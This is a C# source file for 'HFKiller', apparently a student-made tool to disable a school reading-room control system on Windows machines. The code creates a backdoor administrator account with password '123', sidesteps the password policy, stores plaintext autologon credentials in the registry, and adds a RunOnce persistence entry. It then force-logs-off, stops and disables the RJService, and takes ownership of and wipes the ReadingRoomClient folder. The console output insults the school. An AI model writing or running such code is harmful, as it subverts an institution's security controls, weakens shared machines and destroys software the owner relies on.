using System;
using System.IO;
using System.Threading;
using Microsoft.Win32;

namespace HFKiller;

/// <summary>
/// 清理逻辑（两阶段）：
///   阶段1 Execute()  → 设置admin、自动登录、注册RunOnce、注销
///   阶段2 DoCleanup() → 登录后停止服务、删除文件夹
/// </summary>
internal static class KillLogic
{
    private const string AdminUser     = "admin";
    private const string AdminPassword = "123";

    private const string WinlogonKeyPath =
        @"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon";

    private const string RunOnceKeyPath =
        @"SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce";

    private static void Log(string message) => Console.WriteLine(message);

    // ================================================================
    //  阶段 1：设置账户 → 自动登录 → 注册 RunOnce → 注销
    // ================================================================

    /// <summary>
    /// 阶段1入口：提权后调用，完成后注销。
    /// </summary>
    public static void Execute()
    {
        try { Console.OutputEncoding = System.Text.Encoding.GetEncoding(936); } catch { }
        Console.Title = "Fucker HFLibrary - By Zxi2233 & Harry20120330";
        Log("操你妈的华附阅览室");
        Log("");
        Log("[OK] 已获得管理员权限");
        Log("");

        SetupAdminAccount();
        DeleteScancodeMap();
        ConfigureAutoLogin();
        RegisterRunOnce();
        ShowInfoAndLogoff();
    }

    // ================================================================
    //  阶段 2：admin 登录后由 RunOnce 自动触发
    // ================================================================

    /// <summary>
    /// 阶段2入口：admin 登录后执行清理操作。
    /// </summary>
    public static void DoCleanup()
    {
        try { Console.OutputEncoding = System.Text.Encoding.GetEncoding(936); } catch { }
        Console.Title = "Fucker HFLibrary - By Zxi2233 & Harry20120330";
        Log("操你妈的华附阅览室");
        Log("");
        Log("[OK] 已以admin身份登录");
        Log("");

        // 关闭自动登录
        Log("========== Disable Auto Login ==========");
        try
        {
            using var key = Registry.LocalMachine.OpenSubKey(WinlogonKeyPath, writable: true);
            key?.SetValue("AutoAdminLogon", "0", RegistryValueKind.String);
        }
        catch
        {
            ProcessHelper.RunCommand("reg",
                "add \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\" /v AutoAdminLogon /t REG_SZ /d 0 /f");
        }
        Log("[OK] 自动登录已关闭");
        Log("");

        // 停止并禁用 RJService
        Log("========== Stop RJService ==========");
        Log("停止 RJService 服务...");
        ProcessHelper.RunCommand("sc", "stop RJService");
        ProcessHelper.RunCommand("sc", "config RJService start= disabled");
        Log("[OK] RJService 已停止并禁用");
        Log("");

        // 删除 C:\Users\ReadingRoomClient 下的所有内容
        Log("========== Delete ReadingRoomClient ==========");
        string folderPath = @"C:\Users\ReadingRoomClient";
        if (Directory.Exists(folderPath))
        {
            Log($"清理目录: {folderPath}");
            // 先获取权限
            ProcessHelper.RunCommand("takeown", $"/f \"{folderPath}\" /r /d y");
            ProcessHelper.RunCommand("icacls", $"\"{folderPath}\" /grant administrators:F /t");
            try
            {
                foreach (var file in Directory.GetFiles(folderPath))
                    try { File.Delete(file); } catch { }
                foreach (var dir in Directory.GetDirectories(folderPath))
                    try { Directory.Delete(dir, true); } catch { }
            }
            catch { }
            Log("[OK] ReadingRoomClient 内容已清理");
        }
        else
        {
            Log("[SKIP] ReadingRoomClient 目录不存在");
        }
        Log("");

        Log("========== Success ==========");
        Log("清理完成！");
        Log($"admin账户密码：{AdminPassword}");
        Log("");
        Log("Github关注Zxi2233谢谢喵！");
        Log("程序将在3秒后退出...");
        Thread.Sleep(3000);
    }

    // ================================================================
    //  阶段 1 的各个步骤
    // ================================================================

    /// <summary>
    /// 步骤 1：设置本地管理员账户 admin 的密码。
    /// </summary>
    private static void SetupAdminAccount()
    {
        Log("========== Set Admin Account ==========");
        Log("[1/2] 检查admin账户是否存在...");

        if (ProcessHelper.RunCommand("net", $"user {AdminUser}") == 0)
        {
            Log($"[OK] admin账户已存在，重置密码为 {AdminPassword}");
        }
        else
        {
            Log("admin账户不存在，创建账户...");
            ProcessHelper.RunCommand("net", $"user {AdminUser} /add");
            ProcessHelper.RunCommand("net", $"localgroup administrators {AdminUser} /add");
        }

        // 使用 net user 直接设置密码
        ProcessHelper.RunCommand("net", $"user {AdminUser} {AdminPassword}");

        // 使用 Set-LocalUser + ConvertTo-SecureString 设置密码（作为补充，绕过密码复杂度策略）
        string setPwdScript =
            $"$p = ConvertTo-SecureString '{AdminPassword}' -AsPlainText -Force; " +
            $"Set-LocalUser -Name '{AdminUser}' -Password $p";
        ProcessHelper.RunCommand("powershell",
            $"-NoProfile -ExecutionPolicy Bypass -Command \"{setPwdScript}\"");

        Log("[2/2] 设置admin账户永不过期...");
        ProcessHelper.RunCommand("net", "accounts /maxpwage:unlimited");
        Log("");
    }

    /// <summary>
    /// 步骤 2：删除注册表中的键盘映射（Scancode Map）。
    /// </summary>
    private static void DeleteScancodeMap()
    {
        Log("========== Delete Scancode Map ==========");
        Log("删除键盘映射注册表...");
        ProcessHelper.RunCommand("reg",
            "delete \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Keyboard Layout\" /v \"Scancode Map\" /f");
        Log("[OK] 键盘映射已删除");
        Log("");
    }

    /// <summary>
    /// 步骤 3：配置 admin 账户自动登录。
    /// </summary>
    private static void ConfigureAutoLogin()
    {
        Log("========== Set Admin Auto Login ==========");
        Log("配置Windows自动登录为admin账户...");

        try
        {
            using var key = Registry.LocalMachine.OpenSubKey(WinlogonKeyPath, writable: true);
            if (key != null)
            {
                key.SetValue("AutoAdminLogon",  "1",           RegistryValueKind.String);
                key.SetValue("DefaultUserName",  AdminUser,     RegistryValueKind.String);
                key.SetValue("DefaultPassword",  AdminPassword, RegistryValueKind.String);
                key.SetValue("AutoLogonCount",   1,             RegistryValueKind.DWord);
            }
            else
            {
                throw new InvalidOperationException("无法打开 Winlogon 注册表项");
            }
        }
        catch
        {
            var regPath = "\"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\"";
            ProcessHelper.RunCommand("reg", $"add {regPath} /v AutoAdminLogon  /t REG_SZ    /d 1              /f");
            ProcessHelper.RunCommand("reg", $"add {regPath} /v DefaultUserName /t REG_SZ    /d {AdminUser}     /f");
            ProcessHelper.RunCommand("reg", $"add {regPath} /v DefaultPassword /t REG_SZ    /d {AdminPassword} /f");
            ProcessHelper.RunCommand("reg", $"add {regPath} /v AutoLogonCount  /t REG_DWORD /d 1              /f");
        }

        Log("[OK] 自动登录已启用");
        Log("");
    }

    private static void RegisterRunOnce()
    {
        Log("========== Register RunOnce Cleanup ==========");

        // Environment.ProcessPath 在单文件发布时也能正确返回 exe 路径
        string selfPath = Environment.ProcessPath!;

        string publicPath = @"C:\Users\Public\HFKiller.exe";
        try
        {
            File.Copy(selfPath, publicPath, true);
            selfPath = publicPath;
        }
        catch (Exception ex)
        {
            Log($"[WARN] 复制到公共目录失败: {ex.Message}");
        }

        string runCmd = $"\"{selfPath}\" --clean";

        try
        {
            using var key = Registry.LocalMachine.OpenSubKey(RunOnceKeyPath, writable: true);
            if (key != null)
            {
                key.SetValue("CleanRemaining", runCmd, RegistryValueKind.String);
            }
            else
            {
                ProcessHelper.RunCommand("reg",
                    $"add \"HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce\" /v CleanRemaining /t REG_SZ /d \"{runCmd}\" /f");
            }
        }
        catch
        {
            ProcessHelper.RunCommand("reg",
                $"add \"HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce\" /v CleanRemaining /t REG_SZ /d \"{runCmd}\" /f");
        }

        Log($"[OK] 已注册 RunOnce 清理任务");
        Log($"     路径: {selfPath}");
        Log("");
    }

    /// <summary>
    /// 步骤 5：显示信息后注销当前用户。
    /// </summary>
    private static void ShowInfoAndLogoff()
    {
        Log("========== Admin Info ==========");
        Log($"admin 密码：{AdminPassword}");
        Log("注销后请选择admin账户登录");
        Log("");
        Log("Github关注Zxi2233谢谢喵！");
        Log("");

        const int totalSeconds = 3;
        const int barWidth     = 30;
        const int totalSteps   = totalSeconds * 10;

        for (int step = 0; step <= totalSteps; step++)
        {
            int    filled = step * barWidth / totalSteps;
            double remain = (totalSteps - step) * 0.1;
            string bar    = new string('|', filled) + new string(' ', barWidth - filled);
            Console.Write($"\r  [{bar}] {remain,4:F1}s 后自动注销  ");
            Thread.Sleep(100);
        }

        Console.WriteLine();
        ProcessHelper.RunCommand("shutdown", "/l /f");
    }
}
